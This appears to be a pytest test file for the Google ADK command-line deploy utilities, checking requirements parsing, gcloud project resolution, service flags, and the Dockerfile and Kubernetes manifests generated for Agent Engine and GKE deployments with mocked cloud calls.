# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Tests for utilities in cli_deploy."""

from __future__ import annotations

import contextlib
import importlib
import inspect
import io
import json
import logging
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import traceback
import types
from typing import Any
from typing import Callable
from typing import Iterator
from unittest import mock

import click
from click.testing import CliRunner
from packaging.requirements import Requirement
from packaging.utils import canonicalize_name
import pytest

import src.google.adk.cli.cli_deploy as cli_deploy
import src.google.adk.cli.cli_tools_click as cli_tools_click
from src.google.adk.cli.deployers import _dockerfile_template


# Helpers
class _Recorder:
  """A callable object that records every invocation."""

  def __init__(self) -> None:
    self.calls: list[tuple[tuple[Any, ...], dict[str, Any]]] = []

  def __call__(self, *args: Any, **kwargs: Any) -> None:
    self.calls.append((args, kwargs))

  def get_last_call_args(self) -> tuple[Any, ...]:
    """Returns the positional arguments of the last call."""
    if not self.calls:
      raise IndexError("No calls have been recorded.")
    return self.calls[-1][0]

  def get_last_call_kwargs(self) -> dict[str, Any]:
    """Returns the keyword arguments of the last call."""
    if not self.calls:
      raise IndexError("No calls have been recorded.")
    return self.calls[-1][1]


def _allow_origins_args(dockerfile_content: str) -> List[str]:
  """Returns the `--allow_origins` entries of the Dockerfile's exec-form CMD."""
  cmd_line = next(
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("CMD ")
  )
  return [
      arg
      for arg in json.loads(cmd_line[len("CMD ") :])
      if arg.startswith("--allow_origins")
  ]


# Fixtures
_AGENTPLATFORM_SHIM_PACKAGES = (
    "src.google.adk.dependencies",
    "google.adk.dependencies",
)


def _evict_agentplatform_shim(package_name: str) -> None:
  sys.modules.pop(f"{package_name}._agentplatform", None)
  deps_pkg = sys.modules.get(package_name)
  if deps_pkg is not None:
    deps_pkg.__dict__.pop("_agentplatform", None)


@pytest.fixture(autouse=True)
def _isolate_agentplatform_shim() -> Iterator[None]:
  """Evict the agentplatform shim if this test caused its initial import."""
  missing_before = [
      pkg
      for pkg in _AGENTPLATFORM_SHIM_PACKAGES
      if f"{pkg}._agentplatform" not in sys.modules
  ]
  for pkg in missing_before:
    _evict_agentplatform_shim(pkg)
  try:
    yield
  finally:
    for pkg in missing_before:
      _evict_agentplatform_shim(pkg)


@pytest.fixture(autouse=True)
def _mute_click(monkeypatch: pytest.MonkeyPatch) -> None:
  """Suppress click.echo to keep test output clean."""
  monkeypatch.setattr(click, "echo", lambda *a, **k: None)
  monkeypatch.setattr(click, "secho", lambda *a, **k: None)


@pytest.fixture(autouse=True)
def reload_cli_deploy():
  """Reload cli_deploy before each test."""
  importlib.reload(cli_deploy)
  yield  # This allows the test to run after the module has been reloaded.


@pytest.fixture()
def agent_dir(tmp_path: Path) -> Callable[[bool, bool], Path]:
  """
  Return a factory that creates a dummy agent directory tree.
  """

  def _factory(include_requirements: bool, include_env: bool) -> Path:
    base = tmp_path / "agent"
    base.mkdir()
    (base / "agent.py").write_text(
        "# dummy agent\nroot_agent = 'dummy_agent'\n"
    )
    (base / "__init__.py").touch()
    if include_requirements:
      (base / "requirements.txt").write_text("pytest\n")
    if include_env:
      (base / ".env").write_text('TEST_VAR="test_value"\n')
    return base

  return _factory


def test_has_local_path_dependency() -> None:
  """Detects whether requirements.txt lines point to local paths or files."""
  has_local = _dockerfile_template._has_local_path_dependency
  # Remote dependencies (normal requirements)
  assert not has_local("pytest\n")
  assert not has_local("google-adk[a2a]==1.2.0\n")
  assert not has_local("requests>=2.0,<3.0; python_version >= '3.10'\n")
  assert not has_local("pytest  # inline comment\n")
  assert not has_local("# ./local_path_in_comment\n")
  assert not has_local("")

  # Everything else is treated as local
  assert has_local("-e .\n")
  assert has_local("-e.\n")
  assert has_local("-e ./subpkg\n")
  assert has_local("--editable .\n")
  assert has_local("--editable=./subpkg\n")
  assert has_local("./subpkg\n")
  assert has_local("../sibling_pkg\n")
  assert has_local(".\n")
  assert has_local("..\n")
  assert has_local("/opt/local_pkg\n")
  assert has_local("~/my_pkg\n")
  assert has_local("file:///path/to/pkg\n")
  assert has_local("pkg @ file:///path/to/pkg\n")
  assert has_local("pkg @ ./local_pkg\n")
  assert has_local("pkg @ /opt/pkg\n")
  assert has_local("pkg @ https://example.com/pkg.tar.gz\n")
  assert has_local("git+https://github.com/org/repo.git\n")
  assert has_local("https://example.com/package.whl\n")
  assert has_local("--extra-index-url https://pypi.org/simple\n")
  assert has_local("my_package-0.1.0-py3-none-any.whl\n")
  assert has_local("my_package-0.1.0.tar.gz\n")
  assert has_local("pkg.tar.bz2\n")
  assert has_local("pkg.tar.xz\n")
  assert has_local("-r base-requirements.txt\n")
  assert has_local("-rbase.txt\n")
  assert has_local("-c constraints.txt\n")
  assert has_local("-cconstraints.txt\n")
  assert has_local("--find-links ./wheels\n")
  assert has_local("subpkg/\n")
  assert has_local(".\\subpkg\n")


def test_inspect_requirements(tmp_path: Path) -> None:
  """Inspects requirements.txt presence and local dependency flag."""
  inspect = _dockerfile_template.inspect_requirements
  req_file = tmp_path / "requirements.txt"

  assert inspect(str(req_file)) == (False, False)

  req_file.write_text("pytest\n")
  assert inspect(str(req_file)) == (True, False)

  req_file.write_text("-e .\n")
  assert inspect(str(req_file)) == (True, True)


# _resolve_project
def test_resolve_project_with_option() -> None:
  """It should return the explicit project value untouched."""
  assert cli_deploy._resolve_project("my-project") == "my-project"


def test_resolve_project_from_gcloud(monkeypatch: pytest.MonkeyPatch) -> None:
  """It should fall back to `gcloud config get-value project` when no value supplied."""
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="gcp-proj\n"),
  )

  with mock.patch("click.echo") as mocked_echo:
    assert cli_deploy._resolve_project(None) == "gcp-proj"
    mocked_echo.assert_called_once()


def test_resolve_project_from_gcloud_fails(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
  """It should raise an exception if the gcloud command fails."""
  monkeypatch.setattr(
      subprocess,
      "run",
      mock.Mock(side_effect=subprocess.CalledProcessError(1, "cmd", "err")),
  )

  with pytest.raises(subprocess.CalledProcessError):
    cli_deploy._resolve_project(None)


@pytest.mark.parametrize(
    "adk_version, session_uri, artifact_uri, memory_uri, use_local_storage, "
    "expected",
    [
        (
            "1.3.0",
            "sqlite://s",
            "gs://a",
            "rag://m",
            None,
            [
                "--session_service_uri=sqlite://s",
                "--artifact_service_uri=gs://a",
                "--memory_service_uri=rag://m",
            ],
        ),
        (
            "1.2.5",
            "sqlite://s",
            "gs://a",
            "rag://m",
            None,
            [
                "--session_service_uri=sqlite://s",
                "--artifact_service_uri=gs://a",
                "--memory_service_uri=rag://m",
            ],
        ),
        (
            "0.5.0",
            "sqlite://s",
            "gs://a",
            "rag://m",
            None,
            [
                "--session_service_uri=sqlite://s",
                "--artifact_service_uri=gs://a",
                "--memory_service_uri=rag://m",
            ],
        ),
        (
            "1.3.0",
            "sqlite://s",
            None,
            None,
            None,
            ["--session_service_uri=sqlite://s"],
        ),
        (
            "1.3.0",
            None,
            "gs://a",
            "rag://m",
            None,
            ["--artifact_service_uri=gs://a", "--memory_service_uri=rag://m"],
        ),
        (
            "1.2.0",
            None,
            "gs://a",
            None,
            None,
            ["--artifact_service_uri=gs://a"],
        ),
        (
            "1.21.0",
            None,
            None,
            None,
            False,
            ["--no_use_local_storage"],
        ),
        (
            "1.21.0",
            None,
            None,
            None,
            True,
            ["--use_local_storage"],
        ),
        (
            "1.21.0",
            "sqlite://s",
            "gs://a",
            None,
            False,
            [
                "--session_service_uri=sqlite://s",
                "--artifact_service_uri=gs://a",
            ],
        ),
        # A value containing a space stays one argv entry; joining into a
        # single string would have word split it into two flags.
        (
            "1.3.0",
            "sqlite:///tmp/my sessions.db",
            None,
            None,
            None,
            ["--session_service_uri=sqlite:///tmp/my sessions.db"],
        ),
    ],
)
def test_get_service_options_by_adk_version(
    adk_version: str,
    session_uri: str | None,
    artifact_uri: str | None,
    memory_uri: str | None,
    use_local_storage: bool | None,
    expected: list[str],
) -> None:
  """It should return the correct service URI flags for a given ADK version."""
  actual = cli_deploy._get_service_options_by_adk_version(
      adk_version=adk_version,
      session_uri=session_uri,
      artifact_uri=artifact_uri,
      memory_uri=memory_uri,
      use_local_storage=use_local_storage,
  )
  assert actual == expected


def test_print_agent_engine_url() -> None:
  """It should print the correct URL for a fully-qualified resource name."""
  with mock.patch("click.secho") as mocked_secho:
    cli_deploy._print_agent_engine_url(
        "projects/my-project/locations/us-central1/reasoningEngines/123456"
    )
    mocked_secho.assert_called_once()
    call_args = mocked_secho.call_args[0][0]
    assert "my-project" in call_args
    assert "us-central1" in call_args
    assert "123456" in call_args
    assert "playground" in call_args


def test_print_gemini_enterprise_hint() -> None:
  """It should print a pointer to the Gemini Enterprise registration docs."""
  with mock.patch("click.secho") as mocked_secho:
    cli_deploy._print_gemini_enterprise_hint()
    mocked_secho.assert_called_once()
    call_args = mocked_secho.call_args[0][0]
    assert "Gemini Enterprise" in call_args
    assert (
        "https://docs.cloud.google.com/gemini/enterprise/docs/register-and-manage-an-adk-agent"
        in call_args
    )


@pytest.mark.parametrize("include_requirements", [True, False])
def test_to_agent_engine_happy_path(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    include_requirements: bool,
) -> None:
  """Tests the happy path for the `to_agent_engine` function."""
  rmtree_recorder = _Recorder()
  monkeypatch.setattr(shutil, "rmtree", rmtree_recorder)
  create_recorder = _Recorder()

  fake_agentplatform = types.ModuleType("agentplatform")

  class _FakeRuntimes:

    def create(self, **kwargs: Any) -> Any:
      create_recorder(**kwargs)
      return types.SimpleNamespace(
          api_resource=types.SimpleNamespace(
              name="projects/p/locations/l/reasoningEngines/e"
          )
      )

    def update(self, *, name: str, config: dict[str, Any]) -> None:
      del name
      del config

  class _FakeAgentPlatformClient:

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args
      del kwargs
      self.runtimes = _FakeRuntimes()

  fake_agentplatform.Client = _FakeAgentPlatformClient
  monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
  # cli_deploy reaches the SDK through the dependency shim, which binds
  # the module once at its own import. Patching only sys.modules would
  # therefore reach whichever fake happened to be installed first.
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      fake_agentplatform,
  )
  src_dir = agent_dir(include_requirements, False)
  tmp_dir = src_dir.parent / "tmp"
  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      trace_to_cloud=True,
      project="my-gcp-project",
      region="us-central1",
      display_name="My Test Agent",
      description="A test agent.",
      adk_version="1.2.0",
  )
  agent_file = tmp_dir / "Dockerfile"
  assert agent_file.is_file()
  assert len(create_recorder.calls) == 1
  assert str(rmtree_recorder.get_last_call_args()[0]) == str(tmp_dir)

  requirements_file = tmp_dir / "agents" / "agent" / "requirements.txt"
  assert requirements_file.is_file()
  assert (
      "google-cloud-aiplatform[adk,agent_engines]>=2.2,<3"
      in requirements_file.read_text()
  )
  dockerfile_content = agent_file.read_text()
  agent_copy = 'COPY --chown=myuser:myuser "agents/agent/" "/app/agents/agent/"'
  req_copy = (
      'COPY --chown=myuser:myuser "agents/agent/requirements.txt"'
      ' "/app/agents/agent/requirements.txt"'
  )
  req_install = (
      'RUN ["pip", "install", "-r", "/app/agents/agent/requirements.txt"]'
  )
  assert dockerfile_content.index(req_copy) < dockerfile_content.index(
      req_install
  )
  assert dockerfile_content.index(req_install) < dockerfile_content.index(
      agent_copy
  )


def test_to_agent_engine_with_local_dependency_copies_agent_before_pip(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Local dependency preserves copy-before-install order for agent engine."""
  rmtree_recorder = _Recorder()
  monkeypatch.setattr(shutil, "rmtree", rmtree_recorder)
  create_recorder = _Recorder()

  fake_agentplatform = types.ModuleType("agentplatform")

  class _FakeRuntimes:

    def create(self, **kwargs: Any) -> Any:
      create_recorder(**kwargs)
      return types.SimpleNamespace(
          api_resource=types.SimpleNamespace(
              name="projects/p/locations/l/reasoningEngines/e"
          )
      )

    def update(self, *, name: str, config: Dict[str, Any]) -> None:
      del name
      del config

  class _FakeAgentPlatformClient:

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args
      del kwargs
      self.runtimes = _FakeRuntimes()

  fake_agentplatform.Client = _FakeAgentPlatformClient
  monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      fake_agentplatform,
  )

  src_dir = agent_dir(True, False)
  (src_dir / "requirements.txt").write_text("-e .\n")
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      trace_to_cloud=True,
      project="my-gcp-project",
      region="us-central1",
      display_name="My Test Agent",
      description="A test agent.",
      adk_version="1.2.0",
  )

  agent_file = tmp_dir / "Dockerfile"
  assert agent_file.is_file()
  dockerfile_content = agent_file.read_text()

  agent_copy = 'COPY --chown=myuser:myuser "agents/agent/" "/app/agents/agent/"'
  req_copy = 'COPY --chown=myuser:myuser "agents/agent/requirements.txt"'
  req_install = (
      'RUN ["pip", "install", "-r", "/app/agents/agent/requirements.txt"]'
  )

  assert req_copy not in dockerfile_content
  assert req_install in dockerfile_content
  assert agent_copy in dockerfile_content
  assert dockerfile_content.index(agent_copy) < dockerfile_content.index(
      req_install
  )


def test_to_agent_engine_raises_when_explicit_config_file_missing(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """It should fail with a clear error when --agent_engine_config_file is missing."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  src_dir = agent_dir(False, False)
  missing_config = tmp_path / "no_such_agent_engine_config.json"
  expected_abs = str(missing_config.resolve())

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        trace_to_cloud=True,
        project="my-gcp-project",
        region="us-central1",
        display_name="My Test Agent",
        description="A test agent.",
        agent_engine_config_file=str(missing_config),
        adk_version="1.2.0",
    )

  assert "Agent Platform config file not found" in str(exc_info.value)
  assert expected_abs in str(exc_info.value)


@pytest.mark.parametrize(
    "cli_display_name, config_display_name, expected_display_name",
    [
        ("", "Name From Config", "Name From Config"),
        ("Name From CLI", "Name From Config", "Name From CLI"),
        ("", None, "agent"),
        ("", "", "agent"),
    ],
)
def test_to_agent_engine_display_name_precedence(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    cli_display_name: str,
    config_display_name: str | None,
    expected_display_name: str,
) -> None:
  """--display_name wins over the config file, which wins over the folder."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: List[Dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  config: Dict[str, Any] = {}
  if config_display_name is not None:
    config["display_name"] = config_display_name
  (src_dir / ".agent_engine_config.json").write_text(json.dumps(config))

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      display_name=cli_display_name,
      adk_version="1.2.0",
  )

  assert len(captured) == 1
  assert captured[0]["display_name"] == expected_display_name


@pytest.mark.parametrize("include_requirements", [True, False])
def test_to_gke_happy_path(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
    include_requirements: bool,
) -> None:
  """
  Tests the happy path for the `to_gke` function.
  """
  src_dir = agent_dir(include_requirements, False)
  run_recorder = _Recorder()
  rmtree_recorder = _Recorder()

  def mock_subprocess_run(*args, **kwargs):
    run_recorder(*args, **kwargs)
    command_list = args[0]
    if command_list and command_list[0:2] == ["kubectl", "apply"]:
      fake_stdout = "deployment.apps/gke-svc created\nservice/gke-svc created"
      return types.SimpleNamespace(stdout=fake_stdout)
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", rmtree_recorder)

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=True,
      log_level="debug",
      adk_version="1.2.0",
      allow_origins=["http://localhost:3000", "https://my-app.com"],
      session_service_uri="sqlite:///",
      artifact_service_uri="gs://gke-bucket",
  )

  dockerfile_path = tmp_path / "Dockerfile"
  assert dockerfile_path.is_file()
  dockerfile_content = dockerfile_path.read_text()
  assert (
      'CMD ["adk", "api_server", "--with_ui", "--port=9090"'
      in dockerfile_content
  )
  assert (
      'RUN ["pip", "install", "google-adk[a2a]==1.2.0"]' in dockerfile_content
  )
  agent_copy = 'COPY --chown=myuser:myuser "agents/agent/" "/app/agents/agent/"'
  if include_requirements:
    req_copy = (
        'COPY --chown=myuser:myuser "agents/agent/requirements.txt"'
        ' "/app/agents/agent/requirements.txt"'
    )
    req_install = (
        'RUN ["pip", "install", "-r", "/app/agents/agent/requirements.txt"]'
    )
    assert dockerfile_content.index(req_copy) < dockerfile_content.index(
        req_install
    )
    assert dockerfile_content.index(req_install) < dockerfile_content.index(
        agent_copy
    )
  else:
    assert "# No requirements.txt found." in dockerfile_content

  assert len(run_recorder.calls) == 3, "Expected 3 subprocess calls"

  build_args = run_recorder.calls[0][0][0]
  # The image is tagged uniquely per build. kubectl apply diffs the manifest,
  # so reusing one floating tag leaves the Deployment spec unchanged and the
  # freshly pushed image never rolls out.
  image_ref = build_args[build_args.index("--tag") + 1]
  image_name, _, image_tag = image_ref.partition(":")
  assert image_name == "gcr.io/gke-proj/gke-svc"
  assert re.fullmatch(r"\d{8}-\d{6}", image_tag), image_tag

  expected_build_args = [
      cli_deploy._GCLOUD_CMD,
      "builds",
      "submit",
      "--tag",
      image_ref,
      # Without --project the build runs in whatever project gcloud config
      # points at, while the image is tagged for `project`.
      "--project",
      "gke-proj",
      "--verbosity",
      "debug",
      str(tmp_path),
  ]
  assert build_args == expected_build_args

  creds_args = run_recorder.calls[1][0][0]
  expected_creds_args = [
      cli_deploy._GCLOUD_CMD,
      "container",
      "clusters",
      "get-credentials",
      "my-gke-cluster",
      "--region",
      "us-east1",
      "--project",
      "gke-proj",
  ]
  assert creds_args == expected_creds_args

  assert _allow_origins_args(dockerfile_content) == [
      "--allow_origins=http://localhost:3000",
      "--allow_origins=https://my-app.com",
  ]

  apply_args = run_recorder.calls[2][0][0]
  expected_apply_args = [
      "kubectl",
      "apply",
      "-f",
      str(tmp_path / "deployment.yaml"),
  ]
  assert apply_args == expected_apply_args

  deployment_yaml_path = tmp_path / "deployment.yaml"
  assert deployment_yaml_path.is_file()
  yaml_content = deployment_yaml_path.read_text()

  assert "kind: Deployment" in yaml_content
  assert f"image: {image_ref}" in yaml_content
  assert "kind: Service" in yaml_content
  assert "name: gke-svc" in yaml_content
  assert "image: gcr.io/gke-proj/gke-svc" in yaml_content
  assert f"containerPort: 9090" in yaml_content
  assert f"targetPort: 9090" in yaml_content
  assert "type: ClusterIP" in yaml_content
  assert "name: GOOGLE_GENAI_USE_ENTERPRISE" in yaml_content
  assert 'value: "1"' in yaml_content
  assert "name: GOOGLE_CLOUD_PROJECT" in yaml_content
  assert 'value: "gke-proj"' in yaml_content
  assert "name: GOOGLE_CLOUD_LOCATION" in yaml_content
  assert 'value: "us-east1"' in yaml_content

  # 4. Verify cleanup
  assert str(rmtree_recorder.get_last_call_args()[0]) == str(tmp_path)


def test_to_gke_with_local_dependency_copies_agent_before_pip(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """Local requirements.txt deps keep copy-before-install order."""
  run_recorder = _Recorder()
  rmtree_recorder = _Recorder()

  def mock_subprocess_run(*args: Any, **kwargs: Any) -> Any:
    run_recorder(*args, **kwargs)
    return mock.MagicMock(returncode=0)

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", rmtree_recorder)

  src_dir = agent_dir(True, False)
  (src_dir / "requirements.txt").write_text("./subpkg\n")

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=True,
      log_level="debug",
      adk_version="1.2.0",
      allow_origins=["http://localhost:3000"],
      session_service_uri="sqlite:///",
      artifact_service_uri="gs://gke-bucket",
  )

  dockerfile_path = tmp_path / "Dockerfile"
  assert dockerfile_path.is_file()
  dockerfile_content = dockerfile_path.read_text()

  agent_copy = 'COPY --chown=myuser:myuser "agents/agent/" "/app/agents/agent/"'
  req_copy = 'COPY --chown=myuser:myuser "agents/agent/requirements.txt"'
  req_install = (
      'RUN ["pip", "install", "-r", "/app/agents/agent/requirements.txt"]'
  )

  assert req_copy not in dockerfile_content
  assert req_install in dockerfile_content
  assert agent_copy in dockerfile_content
  assert dockerfile_content.index(agent_copy) < dockerfile_content.index(
      req_install
  )


def test_to_gke_without_region_omits_location(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  src_dir = agent_dir(False, False)
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(
          stdout="deployment.apps/gke-svc created\nservice/gke-svc created"
      ),
  )
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region=None,
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
  )

  deployment_yaml_path = tmp_path / "deployment.yaml"
  assert deployment_yaml_path.is_file()
  yaml_content = deployment_yaml_path.read_text()

  assert "name: GOOGLE_GENAI_USE_ENTERPRISE" in yaml_content
  assert 'value: "1"' in yaml_content
  assert "name: GOOGLE_CLOUD_PROJECT" in yaml_content
  assert 'value: "gke-proj"' in yaml_content
  assert "GOOGLE_CLOUD_LOCATION" not in yaml_content


def test_to_gke_installs_telemetry_extras(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """The container must install the extras the telemetry flags need."""
  src_dir = agent_dir(False, False)

  def mock_subprocess_run(*args, **kwargs):
    if args[0][0:2] == ["kubectl", "apply"]:
      return types.SimpleNamespace(stdout="deployment.apps/gke-svc created")
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=True,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
  )

  dockerfile_content = (tmp_path / "Dockerfile").read_text()
  assert (
      'RUN ["pip", "install", "google-adk[a2a,gcp,otel-gcp]==1.2.0"]'
      in dockerfile_content
  )


def test_to_gke_extra_packages_staged_and_copied_into_image(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """An extra package is staged and copied into the image."""
  src_dir = agent_dir(False, False)
  build_dir = tmp_path / "build"
  shared_dir = tmp_path / "common"
  shared_dir.mkdir()
  (shared_dir / "helper.py").write_text("VALUE = 1\n")

  def mock_subprocess_run(*args, **kwargs):
    del kwargs
    if args[0][0:2] == ["kubectl", "apply"]:
      return types.SimpleNamespace(stdout="service/gke-svc created")
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(build_dir),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
      extra_packages=[str(shared_dir)],
  )

  assert (build_dir / "common" / "helper.py").is_file()
  dockerfile_content = (build_dir / "Dockerfile").read_text()
  assert (
      'COPY --chown=myuser:myuser "common/" "/app/common/"'
      in dockerfile_content
  )
  assert 'ENV PYTHONPATH="/app:$PYTHONPATH"' in dockerfile_content


def test_to_gke_extra_packages_deployment_yaml_name_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """An extra package named deployment.yaml would clobber the manifest."""
  src_dir = agent_dir(False, False)
  clashing_file = tmp_path / "outside" / "deployment.yaml"
  clashing_file.parent.mkdir(parents=True)
  clashing_file.write_text("kind: Nothing\n")

  monkeypatch.setattr(subprocess, "run", _Recorder())
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_gke(
        agent_folder=str(src_dir),
        project="gke-proj",
        region="us-east1",
        cluster_name="my-gke-cluster",
        service_name="gke-svc",
        app_name="agent",
        temp_folder=str(tmp_path / "build"),
        port=9090,
        trace_to_cloud=False,
        otel_to_cloud=False,
        with_ui=False,
        log_level="debug",
        adk_version="1.2.0",
        extra_packages=[str(clashing_file)],
    )

  assert "conflicting name" in str(exc_info.value)


@pytest.mark.parametrize("reserved_name", ["Dockerfile", "deployment.yaml"])
def test_to_gke_extra_packages_reserved_name_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
    reserved_name: str,
) -> None:
  """A package basename colliding with Dockerfile or deployment.yaml raises."""
  monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
  src_dir = agent_dir(False, False)
  reserved_pkg = tmp_path / reserved_name
  reserved_pkg.mkdir()

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_gke(
        agent_folder=str(src_dir),
        project="gke-proj",
        region="us-east1",
        cluster_name="cluster",
        service_name="svc",
        app_name="agent",
        temp_folder=str(tmp_path / "deployment"),
        port=8080,
        trace_to_cloud=False,
        otel_to_cloud=False,
        with_ui=False,
        log_level="info",
        adk_version="2.7.1",
        extra_packages=[str(reserved_pkg)],
    )

  assert "conflicting name" in str(exc_info.value)


def test_to_gke_applies_deployment_yaml_directly(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """`to_gke` must apply deployment.yaml directly, not the whole temp folder."""
  src_dir = agent_dir(False, False)
  deployment_dir = tmp_path / "deployment"
  extra_yaml = tmp_path / "config.yaml"
  extra_yaml.write_text("foo: bar\n")

  applied_files: list[str] = []

  def mock_subprocess_run(*args, **kwargs):
    command_list = args[0]
    if command_list[:2] == ["kubectl", "apply"]:
      applied_files.append(command_list[command_list.index("-f") + 1])
      return types.SimpleNamespace(stdout="deployment created")
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="cluster",
      service_name="svc",
      app_name="agent",
      temp_folder=str(deployment_dir),
      port=8080,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="info",
      adk_version="2.7.1",
      extra_packages=[str(extra_yaml)],
  )

  assert len(applied_files) == 1
  assert applied_files[0] == str(deployment_dir / "deployment.yaml")


def test_stage_extra_packages_filters_ignored_patterns(tmp_path: Path) -> None:
  """Directory extra_packages should respect .gitignore patterns."""
  pkg_dir = tmp_path / "my_package"
  pkg_dir.mkdir()
  (pkg_dir / "module.py").write_text("X = 1\n")
  (pkg_dir / ".gitignore").write_text("ignored.py\n*.tmp\n")
  (pkg_dir / "ignored.py").write_text("SECRET = 2\n")
  (pkg_dir / "temp.tmp").write_text("TEMP\n")
  staging_dir = tmp_path / "staging"
  staging_dir.mkdir()

  staged = cli_deploy._stage_extra_packages(
      [(str(pkg_dir), str(tmp_path))],
      str(staging_dir),
  )

  assert staged == ["my_package"]
  staged_pkg = staging_dir / "my_package"
  assert (staged_pkg / "module.py").is_file()
  assert not (staged_pkg / "ignored.py").exists()
  assert not (staged_pkg / "temp.tmp").exists()


def test_to_gke_uses_gcloud_cmd_on_windows(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """On Windows, `to_gke` must invoke gcloud via `_GCLOUD_CMD` (gcloud.cmd).

  Regression test: the GKE deploy path spawns gcloud without a shell, so a bare
  `gcloud` name is not resolved to the `gcloud.cmd` batch script on Windows and
  the deploy fails. Both gcloud invocations must use `_GCLOUD_CMD`.
  """
